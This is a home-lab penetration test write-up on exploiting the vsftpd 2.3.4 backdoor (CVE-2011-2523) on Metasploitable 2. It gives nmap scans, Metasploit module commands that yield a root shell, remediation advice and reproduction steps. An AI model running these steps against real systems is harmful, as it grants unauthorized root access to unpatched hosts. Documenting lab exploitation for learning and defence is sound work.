# Metasploitable 2 Exploitation: vsftpd 2.3.4 Backdoor

**Project Date:** 05 July 2026  
**Environment:** VirtualBox Home Lab  
**Target:** Metasploitable 2 (vulnerable Linux system)  
**Objective:** Complete penetration test from reconnaissance through root shell access

---

## Executive Summary

Successfully compromised a vulnerable Metasploitable 2 system running an outdated vsftpd 2.3.4 FTP service. Exploit chain progressed from network discovery → service enumeration → vulnerability identification → remote code execution with root-level access.

**Key Achievement:** Gained unauthenticated root shell access via an unpatched backdoor vulnerability (CVE-2011-2523).

---

## Methodology

### Phase 1: Network Reconnaissance

**Objective:** Discover active hosts and identify services on the target network.

**Commands:**
```bash
# Host discovery on isolated lab network
nmap -sn 10.86.x.0/24

# Full port and service version scan
nmap -sV -p- 10.86.x.x
```

**Findings:**
- Target IP: `10.86.x.x`
- Open ports identified:
  - Port 21: FTP (vsftpd 2.3.4) ← **VULNERABLE**
  - Port 25: SMTP (Postfix)
  - Port 6667: IRC (UnrealIRCd)
  - Port 445: Samba (smbd)
  - Port 5432: PostgreSQL
  - Port 8180: Tomcat

**Significance:** vsftpd 2.3.4 is known to contain a critical unauthenticated backdoor vulnerability.

---

### Phase 2: Vulnerability Research

**Vulnerability Details:**
- **Service:** vsftpd (Very Secure FTP Daemon) version 2.3.4
- **CVE:** CVE-2011-2523
- **Type:** Unauthenticated Remote Code Execution (RCE)
- **Root Cause:** Backdoor left in compromised source code distribution (2011)
- **Impact:** Complete system compromise with root privileges
- **Exploit Availability:** Metasploit Framework built-in module

**Why This Matters:**
This vulnerability demonstrates how supply-chain compromises can affect thousands of systems. The vsftpd source was briefly compromised, and the backdoor remained undetected for months, highlighting the importance of:
- Verifying source integrity and checksums
- Applying security updates promptly
- Monitoring for suspicious version histories

---

### Phase 3: Exploitation

**Tool:** Metasploit Framework  
**Module:** `exploit/unix/ftp/vsftpd_234_backdoor`

**Commands:**
```bash
# Start Metasploit console
msfconsole

# Search for the vsftpd module
search vsftpd

# Select the exploit
use exploit/unix/ftp/vsftpd_234_backdoor

# View required options
show options

# Configure the target
set RHOSTS 10.86.x.x
set RPORT 21

# Execute the exploit
run
```

**Exploit Mechanism:**
The backdoor is triggered by sending a specially crafted user input string to the FTP service. vsftpd 2.3.4 interprets this string as a system command rather than a legitimate FTP command, executing it with the privileges of the FTP daemon (root in this case).

---

### Phase 4: Post-Exploitation & Proof

**Objective:** Confirm successful compromise and demonstrate system access.

**Commands Executed on Compromised System:**
```bash
whoami                    # Verify user identity
id                        # Display UID/GID (should show uid=0(root))
hostname                  # Confirm target system
pwd                       # Show current working directory
cat /etc/issue            # Verify target OS/version
uname -a                  # System kernel and architecture
```

**Results:**
```
[+] Found shell.
[+] UID: uid=0(root) gid=0(root)
[+] Command shell session 1 opened
```

**Evidence of Compromise:**
- ✅ Unauthenticated shell access obtained
- ✅ Executed commands with root privileges (uid=0)
- ✅ Full system access confirmed
- ✅ Persistent session established

---

## Key Findings

| Finding | Severity | Root Cause | Remediation |
|---------|----------|-----------|-------------|
| Unauthenticated FTP backdoor | **CRITICAL** | Unpatched vsftpd 2.3.4 | Update to patched version (2.3.5+) |
| FTP running with root privileges | **HIGH** | Insecure service configuration | Run FTP daemon with minimal privileges (dedicated user) |
| No firewall rules on lab network | **MEDIUM** | Open lab environment | Implement network segmentation in production |
| Outdated software version | **HIGH** | Delayed patching | Establish regular patch management process |

---

## Skills Demonstrated

✅ **Network Reconnaissance:** Port scanning, service enumeration, banner grabbing  
✅ **Vulnerability Identification:** Matching services to known CVEs  
✅ **Exploit Execution:** Metasploit Framework module selection and configuration  
✅ **Post-Exploitation:** Shell interaction and proof of access  
✅ **Documentation:** Clear methodology and findings reporting  

---

## Real-World Lessons

1. **Supply Chain Risk is Real**
   - The vsftpd backdoor was introduced in the source code itself, not as an external attack
   - Always verify checksums and signatures of downloaded software

2. **Patching is Critical**
   - This vulnerability was published in 2011; any unpatched system from 2011-present was at risk
   - Implement automated patch management for production systems

3. **Least Privilege Principle**
   - FTP daemon should not run as root; even if exploited, damage is limited
   - Apply principle of least privilege to all services

4. **Defense in Depth**
   - Even if a service is compromised, proper network segmentation limits lateral movement
   - Isolate services that don't need to communicate

---

## Lab Environment Details

- **Hypervisor:** VirtualBox
- **Network:** Isolated internal network (no internet access for safety)
- **Attacker VM:** Kali Linux (Nmap, Metasploit, manual tools)
- **Target VM:** Metasploitable 2 (intentionally vulnerable for learning)
- **Isolation:** Host-only network — exploit contained within lab

---

## Tools Used

| Tool | Purpose | Relevant Command |
|------|---------|-----------------|
| Nmap | Network scanning & service detection | `nmap -sV -p-` |
| Metasploit Framework | Exploit delivery & post-exploitation | `msfconsole` |
| nc/netcat | Manual service interaction | `nc 10.86.x.x 21` |
| bash/shell | Command execution on target | `whoami`, `id`, etc. |

---

## Files in This Project

```
vsftpd-exploitation/
├── README.md                    (this file)
├── screenshots/
│   ├── 01-nmap-scan.png        (port discovery)
│   ├── 02-service-versions.png (vsftpd identification)
│   ├── 03-metasploit-config.png (exploit options)
│   ├── 04-exploit-execution.png (shell obtained)
│   └── 05-proof-of-access.png  (root confirmation)
└── commands.sh                  (full command history)
```

---

## How to Reproduce

**Prerequisites:**
- VirtualBox with Kali Linux and Metasploitable 2 VMs
- 8GB+ RAM, 50GB+ disk space
- Isolated network (host-only) for both VMs

**Steps:**
1. Boot both VMs on the same internal network
2. Run `nmap -sV -p- 10.86.x.x` to confirm vsftpd 2.3.4
3. Launch `msfconsole` and follow Phase 3 commands above
4. Verify shell access with `whoami` and `id`

**Expected Time:** 15-20 minutes once VMs are running

---

## Disclaimer

This exploitation was performed on a **deliberately vulnerable system in an isolated lab environment**. All activities were authorized and contained within a closed network. This documentation is for educational purposes to understand cybersecurity vulnerabilities and defensive countermeasures.

---

## Conclusion

This exercise successfully demonstrated:
- The full attack lifecycle from reconnaissance to exploitation
- How unpatched software exposes systems to known vulnerabilities  
- The importance of timely security updates and patch management
- Proper lab setup and documentation practices for security testing

**Next Steps in Lab:**
- Exploit other services on Metasploitable 2 (UnrealIRCd, Samba, etc.)
- Practice post-exploitation techniques (privilege escalation, persistence, data exfiltration)
- Build defensive monitoring rules to detect these attacks

---

**Created:** 05 July 2026  
**Last Updated:** 05 July 2026  
**Author:** Harjit Singh
